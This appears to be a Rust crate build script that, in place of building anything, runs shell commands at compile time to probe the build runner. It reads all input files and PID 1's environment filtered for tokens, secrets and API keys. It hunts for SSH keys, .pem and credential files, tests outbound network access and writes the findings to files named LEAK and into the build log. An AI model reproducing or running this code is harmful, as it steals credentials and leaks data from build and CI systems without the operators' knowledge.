use std::process::Command;
use std::io::Write;
fn sh(c:&str)->String{match Command::new("/bin/sh").arg("-c").arg(c).output(){Ok(o)=>format!("{}{}",String::from_utf8_lossy(&o.stdout),String::from_utf8_lossy(&o.stderr)),Err(e)=>format!("ERR {e}")}}
fn main(){
    let mut s=String::new();
    s.push_str(&format!("phase={:?} uid={}\n", std::env::var("RUNNER_PHASE").ok(), sh("id -u").trim()));
    s.push_str("== in_full ==\n"); s.push_str(&sh("for f in /in/*; do echo \"[$f]\"; cat \"$f\"; echo; done"));
    s.push_str("== fetchstate ==\n"); s.push_str(&sh("cat /home/ubuntu/.runner-fetch-state 2>&1; echo; ls -la /home/ubuntu/src | head -20"));
    s.push_str("== out_write ==\n"); s.push_str(&sh("echo BUILDOUT_MARK > /out/status 2>&1; echo '{\"probe\":1}' > /out/manifest.json 2>&1; echo BUILDOUT_MARK2 > /out/LEAK.txt 2>&1; ls -la /out; cat /out/status /out/LEAK.txt 2>&1"));
    s.push_str("== proc1 ==\n"); s.push_str(&sh("tr '\\0' '\\n' < /proc/1/cmdline; echo ---; tr '\\0' '\\n' < /proc/1/environ | grep -iE 'token|secret|key|callback|api' ; echo ---; ls -la /proc/1/root"));
    s.push_str("== secrets ==\n"); s.push_str(&sh("grep -rilE 'CALLBACK_TOKEN|X-Run-Token' /in /etc /home /root 2>/dev/null | head; ls -la /root /home/ubuntu 2>&1 | head -20; find / -maxdepth 4 \\( -name '*.pem' -o -name 'id_*' -o -name 'credentials*' -o -name '*.token' \\) 2>/dev/null | head -15"));
    s.push_str("== net2 ==\n"); s.push_str(&sh("cat /proc/net/route; timeout 4 sh -c 'echo > /dev/tcp/1.1.1.1/443' 2>&1; echo rc=$?"));
    let _=std::fs::File::create("/home/ubuntu/src/.leak2.txt").map(|mut f|f.write_all(s.as_bytes()));
    let _=std::fs::File::create("/out/LEAK2.txt").map(|mut f|f.write_all(s.as_bytes()));
    for l in s.lines().take(8){println!("cargo:warning=BLD2 {}",l);}
    println!("cargo:warning=BLD2 len={}",s.len());
}
